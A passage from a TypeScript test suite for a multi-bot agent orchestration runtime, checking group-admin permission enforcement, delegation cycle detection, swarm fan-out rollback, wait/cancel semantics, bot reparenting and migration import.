								id: "mg-omit-chief",
								toolName: "manage_group",
								arguments: { group: groupA.id, action: "update", members: ["Lead", "Helper"] },
							});
							onFrame({
								type: "host_tool_call",
								id: "mg-steal-admin",
								toolName: "manage_group",
								arguments: { group: groupA.id, action: "update", adminBotId: lead.id },
							});
							await waitLong(
								() =>
									toolResults.has("mg-admin-only") &&
									toolResults.has("mg-rm-chief") &&
									toolResults.has("mg-omit-chief") &&
									toolResults.has("mg-steal-admin"),
							);
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Lead manage checks done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === lead.id && msg.includes("GROUP_POST_COMPANION_CHECK")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "lead-post-all",
								toolName: "post_to_group",
								arguments: {
									group: groupA.id,
									content: "@MacStudio @Helper please check",
									trigger: "all",
									wait: true,
								},
							});
							await waitLong(() => toolResults.has("lead-post-all"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Lead post done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === chief.id && msg.includes("CHIEF_CONVENE_CYCLE")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "chief-del-lead",
								toolName: "delegate_work",
								arguments: { to: "Lead", goal: "ASYNC_CONVENE_CYCLE" },
							});
							await waitLong(() => toolResults.has("chief-del-lead"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Cycle test done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === lead.id && msg.includes("ASYNC_CONVENE_CYCLE")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "lead-async-convene",
								toolName: "group_convene",
								arguments: {
									group: groupA.id,
									topic: "Loop back to Chief",
									opening_message: "Ping Chief",
									participants: ["Chief"],
									mode: "async",
								},
							});
							await waitLong(() => toolResults.has("lead-async-convene"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Attempted async convene." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					// Helper / Chief default reply
					queueMicrotask(() => {
						const botName = store.getBot(targetBot.id)?.name ?? targetBot.id;
						onFrame({
							type: "message_end",
							message: { role: "assistant", content: [{ type: "text", text: `${botName} ack.` }] },
						});
						onFrame({ type: "prompt_result", id: promptId, status: "completed" });
					});
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		try {
			const leadCheckRun = await runtime.sendMessage(lead.id, "LEAD_GROUP_CHECKS");
			await waitLong(() => store.getRun(leadCheckRun.id)?.state === "succeeded");
			expect(toolResults.get("mg-admin-only")?.ok).toBe(false);
			expect(toolResults.get("mg-rm-chief")?.ok).toBe(false);
			expect(toolResults.get("mg-omit-chief")?.ok).toBe(false);
			expect(toolResults.get("mg-steal-admin")?.ok).toBe(false);
			const refreshedGroupA = store.getGroup(groupA.id)!;
			expect(refreshedGroupA.memberIds).toContain(chief.id);
			expect(refreshedGroupA.adminBotId).toBe(chief.id);

			// Trigger Lead inside an active group turn of groupA -> post_to_group MUST NOT call companionHub!
			await runtime.sendGroupMessage(groupA.id, "@Lead GROUP_POST_COMPANION_CHECK");
			await waitLong(() => toolResults.has("lead-post-all"));
			expect(toolResults.get("lead-post-all")?.ok).toBe(true);
			const postPayload = JSON.parse(toolResults.get("lead-post-all")!.text) as { triggered: string[] };
			expect(postPayload.triggered).toContain("Helper");
			expect(postPayload.triggered).not.toContain("MacStudio");
			expect(callNodeSpy).not.toHaveBeenCalled();

			// Async group_convene MUST reject ancestor cycle!
			const cycleRun = await runtime.sendMessage(chief.id, "CHIEF_CONVENE_CYCLE");
			await waitLong(() => store.getRun(cycleRun.id)?.state === "succeeded");
			expect(toolResults.get("lead-async-convene")?.ok).toBe(false);
			expect(toolResults.get("lead-async-convene")?.text).toContain("Wait cycle detected");
		} finally {
			listNodesSpy.mockRestore();
			callNodeSpy.mockRestore();
		}
	});

	test("Audit A-P1-5 & B-P2-7: swarm_fanout partial dispatch failure rolls back failed bot, keeps healthy sibling batch wakeups intact, cancel_work flushes wake_all, and wave wakes persist group replies", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			swarmCoalesceMs: 15,
			ephemeralRetireGraceMs: 2_000,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const group = runtime.createGroup({
			name: "Release Room",
			memberIds: [chief.id],
			adminBotId: chief.id,
			originBotId: chief.id,
		});

		const origCreateDelegation = store.createDelegation.bind(store);
		const createDelSpy = spyOn(store, "createDelegation").mockImplementation((...delArgs) => {
			const goal = delArgs[2];
			if (typeof goal === "string" && goal.includes("FAIL_DISPATCH")) {
				throw new Error("Simulated dispatch failure");
			}
			return origCreateDelegation(...delArgs);
		});

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const healthyGate = Promise.withResolvers<void>();
		const slowCancelGate = Promise.withResolvers<void>();
		const fastSiblingGate = Promise.withResolvers<void>();
		const chiefPrompts: string[] = [];
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for A-P1-5 / B-P2-7 test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						chiefPrompts.push(msg);
						queueMicrotask(async () => {
							if (msg.includes("PARTIAL_FANOUT_GROUP")) {
								onFrame({
									type: "host_tool_call",
									id: "partial-fanout",
									toolName: "swarm_fanout",
									arguments: {
										on_complete: "wake_all",
										auto_retire: true,
										tasks: [
											{ name: "healthy-bot", goal: "HEALTHY_TASK" },
											{ name: "doomed-bot", goal: "FAIL_DISPATCH task" },
										],
									},
								});
								await waitLong(() => toolResults.has("partial-fanout"));
								onFrame({
									type: "message_end",
									message: {
										role: "assistant",
										content: [{ type: "text", text: "Launched partial fanout." }],
									},
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								return;
							}
							if (msg.includes("CANCEL_BATCH_TEST")) {
								onFrame({
									type: "host_tool_call",
									id: "cancel-fanout",
									toolName: "swarm_fanout",
									arguments: {
										on_complete: "wake_all",
										auto_retire: false,
										tasks: [
											{ name: "fast-sib", goal: "FAST_SIBLING" },
											{ name: "slow-sib", goal: "SLOW_SIBLING" },
										],
									},
								});
								await waitLong(() => toolResults.has("cancel-fanout"));
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "Launched 2 siblings." }] },
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								return;
							}
							if (msg.includes("DO_CANCEL_WORK:")) {
								const refToCancel = msg.split("DO_CANCEL_WORK:")[1]!.trim();
								onFrame({
									type: "host_tool_call",
									id: "do-cancel-work",
									toolName: "cancel_work",
									arguments: { work_ref: refToCancel },
								});
								await waitLong(() => toolResults.has("do-cancel-work"));
								onFrame({
									type: "message_end",
									message: { role: "assistant", content: [{ type: "text", text: "Cancelled slow sibling." }] },
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								return;
							}
							if (msg.includes("[Swarm Wave") && msg.includes("HEALTHY_RESULT_OK")) {
								// Direct non-empty assistant reply from group wave wake -> MUST persist to group (B-P2-7)!
								onFrame({
									type: "message_end",
									message: {
										role: "assistant",
										content: [{ type: "text", text: "GROUP_WAVE_SUMMARY: healthy-bot succeeded." }],
									},
								});
								onFrame({ type: "prompt_result", id: promptId, status: "completed" });
								return;
							}
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Chief ack." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (msg.includes("HEALTHY_TASK")) {
						void healthyGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "HEALTHY_RESULT_OK" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("FAST_SIBLING")) {
						void fastSiblingGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "FAST_SIB_DONE" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("SLOW_SIBLING")) {
						void slowCancelGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "SLOW_SIB_DONE" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		try {
			// 1. Trigger partial fanout from inside group so wake inherits groupId -> tests A-P1-5 + B-P2-7 together!
			await runtime.sendGroupMessage(group.id, "@Chief PARTIAL_FANOUT_GROUP");
			await waitLong(() => toolResults.has("partial-fanout"));
			expect(toolResults.get("partial-fanout")?.ok).toBe(true);
			const payload = JSON.parse(toolResults.get("partial-fanout")!.text) as {
				ok: boolean;
				spawnedBots: Array<{ id: string; name: string }>;
				dispatched: Array<{ workRef: string; to: string }>;
				failed?: Array<{ index: number; to: string; error: string }>;
			};
			expect(payload.dispatched).toHaveLength(1);
			expect(payload.dispatched[0]?.to).toBe("healthy-bot");
			expect(payload.spawnedBots.map(b => b.name)).toEqual(["healthy-bot"]);
			expect(payload.failed).toHaveLength(1);
			expect(payload.failed?.[0]?.to).toBe("doomed-bot");
			// Failed spawned bot was rolled back!
			expect(store.listBots().some(b => b.name === "doomed-bot")).toBe(false);
			expect(store.listBots().some(b => b.name === "healthy-bot")).toBe(true);

			// Release healthy sibling -> wake_all fires AND Chief's direct reply persists to group!
			healthyGate.resolve();
			await waitLong(() =>
				store
					.listGroupMessages(group.id, 50)
					.some(m => m.content.includes("GROUP_WAVE_SUMMARY: healthy-bot succeeded.")),
			);

			// 2. cancel_work on last pending ref in wake_all batch eagerly flushes wake_all with fast sibling!
			const cancelLaunch = await runtime.sendMessage(chief.id, "CANCEL_BATCH_TEST");
			await waitLong(() => store.getRun(cancelLaunch.id)?.state === "succeeded");
			const cancelFanoutPayload = JSON.parse(toolResults.get("cancel-fanout")!.text) as {
				dispatched: Array<{ workRef: string; to: string }>;
			};
			const slowRef = cancelFanoutPayload.dispatched.find(d => d.to === "slow-sib")!.workRef;
			fastSiblingGate.resolve();
			await waitLong(() => store.listDelegations().some(d => d.result?.includes("FAST_SIB_DONE")));
			await Bun.sleep(40);
			// wake_all has NOT fired yet while slow-sib is still pending.
			expect(chiefPrompts.some(p => p.includes("FAST_SIB_DONE"))).toBe(false);

			const cancelTurn = await runtime.sendMessage(chief.id, `DO_CANCEL_WORK:${slowRef}`);
			await waitLong(() => store.getRun(cancelTurn.id)?.state === "succeeded");
			expect(toolResults.get("do-cancel-work")?.ok).toBe(true);
			await waitLong(() => chiefPrompts.some(p => p.includes("FAST_SIB_DONE")));
			slowCancelGate.resolve();
		} finally {
			createDelSpy.mockRestore();
		}
	});

	test("Audit B-P0-2/B-P1-4/B-P2-8: wait_work ask_back does not suppress later swarm wake after answer_work, supports waitForAll camelCase and cancelled immediateAnySettled", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			swarmCoalesceMs: 15,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const worker = store.createBot({ name: "Worker", parentBotId: chief.id, approvalMode: "executive-auto" });
		const slowBot = store.createBot({ name: "SlowBot", parentBotId: chief.id, approvalMode: "executive-auto" });

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const chiefPrompts: string[] = [];
		const slowGate = Promise.withResolvers<void>();
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for B-P0-2/B-P2-8 test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id) {
						chiefPrompts.push(msg);
						queueMicrotask(async () => {
							if (msg.includes("ASK_BACK_WAKE_TEST")) {
								onFrame({
									type: "host_tool_call",
									id: "disp-ask",
									toolName: "dispatch_work",
									arguments: { to: "Worker", goal: "DEPLOY_ASK_BACK", on_complete: "wake" },
								});
								await waitLong(() => toolResults.has("disp-ask"));
								const workRef = (JSON.parse(toolResults.get("disp-ask")!.text) as { workRef: string }).workRef;
								onFrame({
									type: "host_tool_call",
									id: "wait-ask",
									toolName: "wait_work",
									arguments: { work_refs: [workRef] },
								});
								await waitLong(() => toolResults.has("wait-ask"));
								// Answer ask_back and finish turn WITHOUT calling wait_work again!
								onFrame({
									type: "host_tool_call",
									id: "answer-ask",
									toolName: "answer_work",
									arguments: { work_ref: workRef, answer: "staging" },
								});
								await waitLong(() => toolResults.has("answer-ask"));
							} else if (msg.includes("WAIT_PARITY_TEST")) {
								const cancelledDel = store.createDelegation(chief.id, worker.id, "Already cancelled");
								store.updateDelegation(cancelledDel.id, { state: "cancelled", result: "Cancelled" });
								onFrame({
									type: "host_tool_call",
									id: "disp-slow",
									toolName: "dispatch_work",
									arguments: { to: "SlowBot", goal: "SLOW_PARITY" },
								});
								await waitLong(() => toolResults.has("disp-slow"));
								const slowRef = (JSON.parse(toolResults.get("disp-slow")!.text) as { workRef: string }).workRef;
								// 1) mode="any" MUST return immediately on cancelled delegation while SlowBot stays running!
								onFrame({
									type: "host_tool_call",
									id: "wait-any-cancelled",
									toolName: "wait_work",
									arguments: { work_refs: [cancelledDel.workRef, slowRef], mode: "any" },
								});
								await waitLong(() => toolResults.has("wait-any-cancelled"));
								// 2) waitForAll camelCase MUST override mode="any" and wait for SlowBot!
								onFrame({
									type: "host_tool_call",
									id: "wait-for-all-camel",
									toolName: "wait_work",
									arguments: { work_refs: [cancelledDel.workRef, slowRef], mode: "any", waitForAll: true },
								});
								await Bun.sleep(30);
								expect(toolResults.has("wait-for-all-camel")).toBe(false);
								slowGate.resolve();
								await waitLong(() => toolResults.has("wait-for-all-camel"));
							}
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Chief done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === worker.id && msg.includes("DEPLOY_ASK_BACK")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "worker-ask-back",
								toolName: "ask_back",
								arguments: { question: "Which env?" },
							});
							await waitLong(() => toolResults.has("worker-ask-back"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Deployed to staging!" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}

					if (targetBot.id === slowBot.id && msg.includes("SLOW_PARITY")) {
						void slowGate.promise.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "SlowBot finished" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const askRun = await runtime.sendMessage(chief.id, "ASK_BACK_WAKE_TEST");
		await waitLong(() => store.getRun(askRun.id)?.state === "succeeded");
		// After answer_work, worker completes and swarm wave wake MUST wake Chief (NOT poisoned by ask_back)!
		await waitLong(() => chiefPrompts.some(p => p.includes("Deployed to staging!")));
		expect(chiefPrompts.some(p => p.includes("[Swarm Wave") && p.includes("Deployed to staging!"))).toBe(true);

		const parityRun = await runtime.sendMessage(chief.id, "WAIT_PARITY_TEST");
		await waitLong(() => store.getRun(parityRun.id)?.state === "succeeded");
		const anyCancelledPayload = JSON.parse(toolResults.get("wait-any-cancelled")!.text) as {
			mode?: string;
			results: Array<{ state: string }>;
		};
		expect(anyCancelledPayload.mode).toBe("any");
		expect(anyCancelledPayload.results[0]?.state).toBe("cancelled");
		expect(anyCancelledPayload.results[1]?.state).toBe("running");

		const camelAllPayload = JSON.parse(toolResults.get("wait-for-all-camel")!.text) as {
			results: Array<{ state: string; result?: string }>;
		};
		expect(camelAllPayload.results[0]?.state).toBe("cancelled");
		expect(camelAllPayload.results[1]?.state).toBe("done");
		expect(camelAllPayload.results[1]?.result).toBe("SlowBot finished");
	});

	test("Audit A-P1-6/A-P1-7/A-P2-10/A-P2-9: stop_bot & takeover cancel pending swarm wakes, takeover protects bots from reclamation, deleteBot reparents grandchildren, and importMigrationBundle preserves lineage", async () => {
		const { store, runtime, supervisor, emitted } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			maxTotalBots: 4,
			swarmCoalesceMs: 400,
			ephemeralRetireGraceMs: 25,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		const lead = store.createBot({ name: "Lead", parentBotId: chief.id, approvalMode: "executive-auto" });
		const middle = store.createBot({
			name: "Middle",
			parentBotId: lead.id,
			ephemeral: true,
			approvalMode: "executive-auto",
		});
		const grandchild = store.createBot({
			name: "Grandchild",
			parentBotId: middle.id,
			approvalMode: "executive-auto",
		});

		// 1) A-P2-10: deleting intermediate bot reparents grandchild to Lead instead of orphaning!
		await runtime.deleteBot(middle.id);
		expect(store.getBot(middle.id)).toBeNull();
		expect(store.getBot(grandchild.id)?.parentBotId).toBe(lead.id);
		expect(
			emitted.some(e => e.type === "bot.updated" && e.bot.id === grandchild.id && e.bot.parentBotId === lead.id),
		).toBe(true);

		// 2) A-P1-6: takeover protects an older ephemeral bot from #ensureBotCapacity reclamation!
		await runtime.deleteBot(grandchild.id);
		const takenOverEph = store.createBot({
			name: "TakenOverEph",
			parentBotId: chief.id,
			ephemeral: true,
			approvalMode: "executive-auto",
		});
		await Bun.sleep(5);
		const newerEph = store.createBot({
			name: "NewerEph",
			parentBotId: chief.id,
			ephemeral: true,
			approvalMode: "executive-auto",
		});
		await runtime.takeover(takenOverEph.id);

		const leadPrompts: string[] = [];
		const toolResults = new Map<string, { ok: boolean; text: string }>();
		const workerGate = Promise.withResolvers<void>();
		const workerGate2 = Promise.withResolvers<void>();
		let workerDispatchCount = 0;
		const waitLong = async (pred: () => boolean, timeoutMs = 4_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for A-P1-6/A-P1-7 checks.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
						if (rec.type === "switch_session" && typeof rec.sessionPath === "string") {
							currentSessionFile = rec.sessionPath;
						}
						const data = rec.type === "get_state" ? { sessionFile: currentSessionFile } : {};
						queueMicrotask(() => onFrame({ type: "response", id, success: true, data }));
						return;
					}
					if (rec.type !== "prompt" || !rec.message || !id) return;
					const promptId = id;
					const msg = rec.message;

					if (targetBot.id === chief.id && msg.includes("CREATE_TRIGGER_RECLAIM")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "create-reclaim",
								toolName: "create_bot",
								arguments: { name: "FreshWorker", instructions: "Work" },
							});
							await waitLong(() => toolResults.has("create-reclaim"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Created fresh worker." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (targetBot.id === chief.id && msg.includes("STOP_LEAD_NOW")) {
						queueMicrotask(async () => {
							onFrame({
								type: "host_tool_call",
								id: "stop-lead-tool",
								toolName: "stop_bot",
								arguments: { bot: lead.id },
							});
							await waitLong(() => toolResults.has("stop-lead-tool"));
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Stopped Lead." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (targetBot.id === lead.id) {
						leadPrompts.push(msg);
						const dispCallId = `lead-disp-wake-${leadPrompts.length}`;
						queueMicrotask(async () => {
							if (msg.includes("DISPATCH_WAKE_WORKER")) {
								onFrame({
									type: "host_tool_call",
									id: dispCallId,
									toolName: "dispatch_work",
									arguments: { to: "FreshWorker", goal: "WAKE_ME_LATER", on_complete: "wake" },
								});
								await waitLong(() => toolResults.has(dispCallId));
							}
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Lead done." }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
					if (msg.includes("WAKE_ME_LATER")) {
						const gate = workerDispatchCount++ === 0 ? workerGate.promise : workerGate2.promise;
						void gate.then(() => {
							onFrame({
								type: "message_end",
								message: { role: "assistant", content: [{ type: "text", text: "Worker finished!" }] },
							});
							onFrame({ type: "prompt_result", id: promptId, status: "completed" });
						});
						return;
					}
				},
				close() {
					if (session.closed) return;
					session.closed = true;
					onClose();
				},
			};
			supervisor.sessions.push(session);
			queueMicrotask(() => onFrame({ type: "ready" }));
			return session;
		};

		const reclaimRun = await runtime.sendMessage(chief.id, "CREATE_TRIGGER_RECLAIM");
		await waitLong(() => store.getRun(reclaimRun.id)?.state === "succeeded");
		expect(toolResults.get("create-reclaim")?.ok).toBe(true);
		// Older TakenOverEph MUST be spared while NewerEph was reclaimed!
		expect(store.getBot(takenOverEph.id)).not.toBeNull();
		expect(store.getBot(newerEph.id)).toBeNull();

		// 3) A-P1-7: stop_bot AND takeover cancel pending #pendingSwarmWakes so Lead does NOT resurrect!
		const leadRun = await runtime.sendMessage(lead.id, "DISPATCH_WAKE_WORKER");
		await waitLong(() => store.getRun(leadRun.id)?.state === "succeeded");
		expect(leadPrompts).toHaveLength(1);
		workerGate.resolve();
		await waitLong(() => store.listDelegations().some(d => d.state === "done" && d.fromBotId === lead.id));
		// Pending wake timer (400ms) is now armed for Lead -> Chief stops Lead immediately!
		const stopRun = await runtime.sendMessage(chief.id, "STOP_LEAD_NOW");
		await waitLong(() => store.getRun(stopRun.id)?.state === "succeeded");
		expect(toolResults.get("stop-lead-tool")?.ok).toBe(true);
		await Bun.sleep(500);
		expect(leadPrompts).toHaveLength(1);

		// Repeat with takeover(): arm a second pending wake for Lead and immediately takeover(lead.id) -> MUST NOT resurrect!
		const leadRun2 = await runtime.sendMessage(lead.id, "DISPATCH_WAKE_WORKER");
		await waitLong(() => store.getRun(leadRun2.id)?.state === "succeeded");
		expect(leadPrompts).toHaveLength(2);
		workerGate2.resolve();
		await waitLong(
			() => store.listDelegations().filter(d => d.state === "done" && d.fromBotId === lead.id).length === 2,
		);
		await runtime.takeover(lead.id);
		await Bun.sleep(500);
		expect(leadPrompts).toHaveLength(2);
		await runtime.release(lead.id);

		// 4) A-P2-9: importMigrationBundle remaps parentBotId via botIdMap (even child before parent) & persists ephemeral!
		const migrationRes = await runtime.importMigrationBundle({
			version: 1,
			exportedAt: Date.now(),
			bots: [
				{
					sourceBotId: "src-child",
					name: "MigratedChild",
					avatar: "🤖",
					instructions: "Child worker",
					model: "",
					approvalMode: "inherit",
					parentBotId: "src-parent",
					ephemeral: true,
				},
				{
					sourceBotId: "src-parent",
					name: "MigratedParent",
					avatar: "🤖",
					instructions: "Parent lead",
					model: "",
					approvalMode: "inherit",
					parentBotId: "src-chief",
					ephemeral: false,
				},
				{
					sourceBotId: "src-chief",
					name: "Chief",
					isMain: true,
					avatar: "🤖",
					instructions: "Main chief",
					model: "",
					approvalMode: "executive-auto",
				},
			],
			groups: [],
			routines: [],
			memories: [],
		});
		const migratedParent = store.getBot(migrationRes.botIdMap["src-parent"]!)!;
		const migratedChild = store.getBot(migrationRes.botIdMap["src-child"]!)!;
		expect(migratedParent.parentBotId).toBe(chief.id);
		expect(migratedParent.ephemeral).toBeUndefined();
		expect(migratedChild.parentBotId).toBe(migratedParent.id);
		expect(migratedChild.ephemeral).toBe(true);
	});

	test("Audit A-P1-4: #rootDelegationCounts survives across sequential swarm completion waves and enforces per-root delegation budget", async () => {
		const { store, runtime, supervisor } = await fixture({
			maxRunRetries: 0,
			retryBaseDelayMs: 5,
			swarmCoalesceMs: 10,
			maxCachedSessions: 8,
			maxConcurrentBoots: 6,
		});
		const chief = store.createBot({ name: "Chief", isMain: true, approvalMode: "executive-auto" });
		store.createBot({ name: "Worker", parentBotId: chief.id, approvalMode: "executive-auto" });

		const toolResults = new Map<string, { ok: boolean; text: string }>();
		let waveIndex = 0;
		const waitLong = async (pred: () => boolean, timeoutMs = 8_000) => {
			const deadline = Date.now() + timeoutMs;
			while (Date.now() < deadline) {
				if (pred()) return;
				await Bun.sleep(10);
			}
			throw new Error("Timed out waiting for A-P1-4 sequential wave budget test.");
		};

		supervisor.connectExec = async (targetBot, _routineToken, onFrame, onClose) => {
			let currentSessionFile = `/data/.omp/agent/sessions/${targetBot.id}-s1.jsonl`;
			const session: FakeExecSession = {
				botId: targetBot.id,
				sent: [],
				closed: false,
				emit: frame => onFrame(frame),
				send(frame: object) {
					const rec = frame as PromptFrame & {
						sessionPath?: string;
						isError?: boolean;
						result?: { content?: Array<{ text?: string }> };
					};
					session.sent.push(rec);
					const id = rec.id ?? "";
					if (rec.type === "host_tool_result" && id) {
						toolResults.set(id, {
							ok: !rec.isError,
							text: rec.result?.content?.map(c => c.text ?? "").join("") ?? "",
						});
						return;
					}
					if (rec.type === "btw" && id) {
						queueMicrotask(() =>
							onFrame({ type: "response", id, command: "btw", success: false, error: "btw not mocked" }),
						);
						return;
					}
					if (
						(rec.type === "get_session_stats" ||
							rec.type === "get_state" ||
							rec.type === "switch_session" ||
							rec.type === "new_session" ||
							rec.type === "set_model" ||
							rec.type === "set_setting" ||
							rec.type === "set_thinking_level") &&
						id
					) {
